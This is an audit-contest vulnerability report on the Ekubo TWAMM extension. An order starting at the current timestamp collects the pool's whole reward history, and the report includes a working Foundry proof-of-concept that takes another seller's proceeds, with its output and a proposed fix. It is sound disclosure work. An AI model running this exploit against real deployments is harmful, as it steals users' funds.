<!-- box: Title -->

# TWAMM order starting at block.timestamp is paid the pool's whole reward history, taking other sellers' proceeds

<!-- box: Asset / component -->
**Asset / component:** `TWAMM` extension, `src/extensions/TWAMM.sol:84-111` (`getRewardRateInside`) and `:195-299` (order update in `handleForwardData`), reached through `Orders.mintAndIncreaseSellAmount` and `Orders.collectProceeds` (code-423n4/2025-11-ekubo)

<!-- box: Severity claimed -->
**Severity claimed:** Medium. The test shows a seller's proceeds taken by another account, but only in a block whose timestamp is a multiple of 256, which never happens on Ethereum mainnet: an external requirement on the deployment chain.

<!-- box: Impact category -->
**Impact category:** Theft of unclaimed yield (TWAMM order proceeds owed to other sellers)

<!-- box: Summary -->
## Summary
An order created with `startTime == block.timestamp` gets a reward snapshot of 0, and its start time is never registered, so `poolRewardRatesBefore[startTime]` stays 0. One second later `getRewardRateInside` returns the pool's whole cumulative reward rate, and the order is paid as if it had sold since the pool began, out of other orders' proceeds.

<!-- box: Vulnerability details -->
## Vulnerability details
At the start time the function returns 0; later it subtracts a start value that was never written:

```solidity
// src/extensions/TWAMM.sol:96-110
        } else if (block.timestamp > config.startTime()) {   // <- equal to start falls through to "return 0"
            uint256 offset = LibBit.rawToUint(!config.isToken1());

            //  note that we check gt because if it's equal to start time, then the reward rate inside is necessarily 0
            uint256 rewardRateStart =
                uint256(TWAMMStorageLayout.poolRewardRatesBeforeSlot(poolId, config.startTime()).add(offset).load());
            uint256 rewardRateCurrent = uint256(TWAMMStorageLayout.poolRewardRatesSlot(poolId).add(offset).load());

            unchecked {
                result = rewardRateCurrent - rewardRateStart;   // <- rewardRateStart is 0 for an unregistered start time
            }
        } else {
            // less than or equal to start time
            // returns 0
```

The order update stores that 0 as the snapshot (`TWAMM.sol:224`, `:267`) and registers only the end time:

```solidity
// src/extensions/TWAMM.sol:271-298
                if (block.timestamp < startTime) {
                    _updateTime(poolId, startTime, saleRateDelta, isToken1, numOrdersChange);
                    _updateTime(poolId, endTime, -int256(saleRateDelta), isToken1, numOrdersChange);
                } else {   // <- start == now lands here; startTime is never written
                    ...
                    // only update the end time
                    _updateTime(poolId, endTime, -int256(saleRateDelta), isToken1, numOrdersChange);
```

`poolRewardRatesBefore[time]` is written only by `_updateTime` (`TWAMM.sol:166`) or when execution crosses an initialized time (`TWAMM.sol:547`). Collection (`TWAMM.sol:359-361`) pays `(rewardRateInside - 0) * saleRate`. `isTimeValid` accepts `startTime == block.timestamp` only when it is a multiple of 256 (`math/time.sol:17-30`, `:34-39`).

<!-- box: Impact -->
## Impact
Sellers with open TWAMM orders lose the proceeds their orders bought. In the test, Bob sells `1e20` token1 and has accrued `44348215618933850797` token0 when the attacker opens a 256-second order selling `0.39e18` token1 that starts at the current timestamp. One second later the attacker collects `44278635867140040964` token0, 99.84% of Bob's accrued amount (44278635867140040964 / 44348215618933850797), cancels, and ends `+44278635867140040964` token0 and `-5408203125000000` token1. Bob's `collectProceeds` then reverts with `SavedBalanceOverflow`: TWAMM's saved balance no longer covers his proceeds.

The payout follows the sale-rate ratio: 6543114240000000000000000 / 6553600000000000000000000 = 0.9984, and 44348215618933850797 × 0.9984 = 44277258473943556635; the remaining 1377393196484329 is the one second that really passed.

Precondition, stated plainly: the attacker's transaction must land in a block whose timestamp is a multiple of 256. Ethereum mainnet block timestamps never fall on such a value, so the attack cannot run on mainnet. It needs a deployment on a chain where block timestamps can hit those values, a pool with accrued TWAMM rewards, and a start time no other order uses.

<!-- box: Proof of concept -->
## Proof of concept
1. Bob opens an order selling `1e20` token1 until `t0 + 65536`.
2. `vm.warp` moves to `t0 + 30720`, a multiple of 256.
3. The attacker opens a 256-second order selling `0.39e18` token1 starting at that timestamp.
4. One second later it calls `collectProceeds`, then `decreaseSaleRate`.
5. Bob's `collectProceeds` reverts.

Mocks: `PlainERC20` is a minimal token written for the test; it stands in for the standard ERC20s the README supports. `deployCodeTo` (forge-std, built on `vm.etch`) places the real TWAMM code at an address whose top byte encodes its call points, standing in for the mined address `Core.registerExtension` requires (`Core.sol:50-53`, `types/callPoints.sol:53-54`). `vm.warp` sets the timestamp; the test does not show a real chain producing it.

Save both files in `test/poc/twamm/`. `PoCBase.sol`:

```solidity
// SPDX-License-Identifier: UNLICENSED
pragma solidity >=0.8.30;

import {Test} from "forge-std/Test.sol";
import {Core} from "../../../src/Core.sol";
import {ICore} from "../../../src/interfaces/ICore.sol";
import {TWAMM} from "../../../src/extensions/TWAMM.sol";
import {ITWAMM} from "../../../src/interfaces/extensions/ITWAMM.sol";
import {Orders} from "../../../src/Orders.sol";
import {Positions} from "../../../src/Positions.sol";
import {PoolKey} from "../../../src/types/poolKey.sol";
import {PoolConfig, createFullRangePoolConfig} from "../../../src/types/poolConfig.sol";
import {OrderKey} from "../../../src/types/orderKey.sol";
import {createOrderConfig} from "../../../src/types/orderConfig.sol";
import {MIN_TICK, MAX_TICK} from "../../../src/math/constants.sol";

/// Plain ERC20 used only as a pool token (standard behaviour: balances change only on transfer/transferFrom).
contract PlainERC20 {
    string public name = "T";
    string public symbol = "T";
    uint8 public decimals = 18;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
    }

    function approve(address s, uint256 a) external returns (bool) {
        allowance[msg.sender][s] = a;
        return true;
    }

    function transfer(address to, uint256 a) external returns (bool) {
        balanceOf[msg.sender] -= a;
        balanceOf[to] += a;
        return true;
    }

    function transferFrom(address f, address to, uint256 a) external returns (bool) {
        if (allowance[f][msg.sender] != type(uint256).max) allowance[f][msg.sender] -= a;
        balanceOf[f] -= a;
        balanceOf[to] += a;
        return true;
    }
}

/// Deploys the real in-scope contracts. The only cheatcode used for deployment is deployCodeTo, to place the TWAMM
/// extension at an address whose top byte encodes its call points (this is how any deployer must mine the address).
abstract contract PoCBase is Test {
    Core core;
    TWAMM twamm;
    Orders orders;
    Positions positions;
    PlainERC20 token0;
    PlainERC20 token1;
    PoolKey poolKey;

    address owner = makeAddr("owner");
    address lp = makeAddr("lp");
    address alice = makeAddr("alice");
    address bob = makeAddr("bob");

    uint64 constant FEE = uint64((uint256(1) << 64) / 100); // 1%

    function setUp() public virtual {
        vm.warp(1 << 20);
        core = new Core();
        // TWAMM call points: afterInitializePool(128) | beforeSwap(64) | beforeUpdatePosition(16) | beforeCollectFees(4)
        address twammAddr = address(uint160(0xD4) << 152 | uint160(0x1234));
        deployCodeTo("src/extensions/TWAMM.sol:TWAMM", abi.encode(core), twammAddr);
        twamm = TWAMM(twammAddr);
        orders = new Orders(core, ITWAMM(twammAddr), owner);
        positions = new Positions(core, owner, 0, 0);

        PlainERC20 a = new PlainERC20();
        PlainERC20 b = new PlainERC20();
        (token0, token1) = address(a) < address(b) ? (a, b) : (b, a);

        poolKey = PoolKey(address(token0), address(token1), createFullRangePoolConfig(FEE, twammAddr));
        core.initializePool(poolKey, 0);

        address[3] memory users = [lp, alice, bob];
        for (uint256 i; i < 3; i++) {
            token0.mint(users[i], 1e30);
            token1.mint(users[i], 1e30);
            vm.startPrank(users[i]);
            token0.approve(address(positions), type(uint256).max);
            token1.approve(address(positions), type(uint256).max);
            token0.approve(address(orders), type(uint256).max);
            token1.approve(address(orders), type(uint256).max);
            vm.stopPrank();
        }

        vm.prank(lp);
        positions.mintAndDeposit(poolKey, MIN_TICK, MAX_TICK, 1e21, 1e21, 0);
    }

    function _orderKey(bool sellToken1, uint64 start, uint64 end) internal view returns (OrderKey memory) {
        return OrderKey(address(token0), address(token1), createOrderConfig(FEE, sellToken1, start, end));
    }
}
```

`TWAMMStartNowOrder.t.sol`:

```solidity
// SPDX-License-Identifier: UNLICENSED
pragma solidity >=0.8.30;

import {PoCBase} from "./PoCBase.sol";
import {OrderKey} from "../../../src/types/orderKey.sol";
import {CoreLib} from "../../../src/libraries/CoreLib.sol";
import {ICore} from "../../../src/interfaces/ICore.sol";
import {MIN_TICK, MAX_TICK} from "../../../src/math/constants.sol";
import {SqrtRatio} from "../../../src/types/sqrtRatio.sol";
import {console} from "forge-std/console.sol";

contract TWAMMStartNowOrderTest is PoCBase {
    using CoreLib for *;

    // an order whose startTime == block.timestamp gets a reward snapshot of 0, but later its reward-rate-inside is
    // computed against poolRewardRatesBefore[startTime], which was never written (0). The order is paid the pool's whole
    // historical reward rate times its sale rate, i.e. other sellers' proceeds.
    function test_orderStartingNowCollectsPoolHistoryProceeds() public {
        uint64 t0 = uint64(1 << 20);
        // bob (victim) sells token1 for token0 for a long period
        OrderKey memory okC = _orderKey(true, 0, t0 + 65536);
        vm.prank(bob);
        (uint256 idC, uint112 rateC) = orders.mintAndIncreaseSellAmount(okC, 1e20, type(uint112).max);

        uint64 tA = t0 + 30720; // multiple of 256: a valid start time when block.timestamp == tA
        vm.warp(tA);
        (,,, uint128 carolOwed) = orders.executeVirtualOrdersAndGetCurrentOrderInfo(idC, okC);
        console.log("bob's (victim) accrued proceeds, token0", carolOwed);

        // attacker (alice) opens an order selling token1 that starts exactly now and ends 256s later
        OrderKey memory okA = _orderKey(true, tA, tA + 256);
        uint256 a0Before = token0.balanceOf(alice);
        uint256 a1Before = token1.balanceOf(alice);
        vm.prank(alice);
        (uint256 idA, uint112 rateA) = orders.mintAndIncreaseSellAmount(okA, 0.39e18, type(uint112).max);
        console.log("attacker sale rate / victim sale rate", rateA, rateC);

        vm.warp(tA + 1);
        vm.startPrank(alice);
        uint128 stolen = orders.collectProceeds(idA, okA);
        orders.decreaseSaleRate(idA, okA, rateA); // take back the unsold token1
        vm.stopPrank();
        console.log("attacker collected token0 after 1 second", stolen);
        int256 net0 = int256(token0.balanceOf(alice)) - int256(a0Before);
        int256 net1 = int256(token1.balanceOf(alice)) - int256(a1Before);
        console.log("attacker net token0 / net token1 (wei)");
        console.logInt(net0);
        console.logInt(net1);
        // fair value: 1 second of selling at rateA is ~rateA/2^32 token1 (~1.5e15) worth ~1.5e15 token0
        assertGt(stolen, 1e19, "far more than one second of sales can buy");
        assertGt(net0 + net1, 1e19, "attacker profit in tokens (pool price ~1)");

        // the victim can no longer collect what the pool owes him
        vm.prank(bob);
        vm.expectRevert(bytes4(0x1293d6fa)); // SavedBalanceOverflow
        orders.collectProceeds(idC, okC);
    }
}
```

Run from the repository root:

```
forge test --match-path 'test/poc/twamm/TWAMMStartNowOrder.t.sol' --match-test 'test_orderStartingNowCollectsPoolHistoryProceeds' -vv
```

Output:

```
Ran 1 test for test/poc/twamm/TWAMMStartNowOrder.t.sol:TWAMMStartNowOrderTest
[PASS] test_orderStartingNowCollectsPoolHistoryProceeds() (gas: 968146)
Logs:
  bob's (victim) accrued proceeds, token0 44348215618933850797
  attacker sale rate / victim sale rate 6543114240000000000000000 6553600000000000000000000
  attacker collected token0 after 1 second 44278635867140040964
  attacker net token0 / net token1 (wei)
  44278635867140040964
  -5408203125000000

Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 5.28ms (1.82ms CPU time)

Ran 1 test suite in 6.43ms (5.28ms CPU time): 1 tests passed, 0 failed, 0 skipped (1 total tests)
```

<!-- box: Recommended fix -->
## Recommended fix
Use the same formula at the start time as after it, so the creation snapshot and later reads subtract the same base. Untested.

```diff
@@ src/extensions/TWAMM.sol @@
-        } else if (block.timestamp > config.startTime()) {
+        } else if (block.timestamp >= config.startTime()) {
             uint256 offset = LibBit.rawToUint(!config.isToken1());
 
-            //  note that we check gt because if it's equal to start time, then the reward rate inside is necessarily 0
             uint256 rewardRateStart =
```

<!-- box: References -->
## References
- https://github.com/code-423n4/2025-11-ekubo/blob/main/src/extensions/TWAMM.sol#L84-L111
- https://github.com/code-423n4/2025-11-ekubo/blob/main/src/extensions/TWAMM.sol#L195-L299
- https://github.com/code-423n4/2025-11-ekubo/blob/main/src/math/time.sol#L17-L40
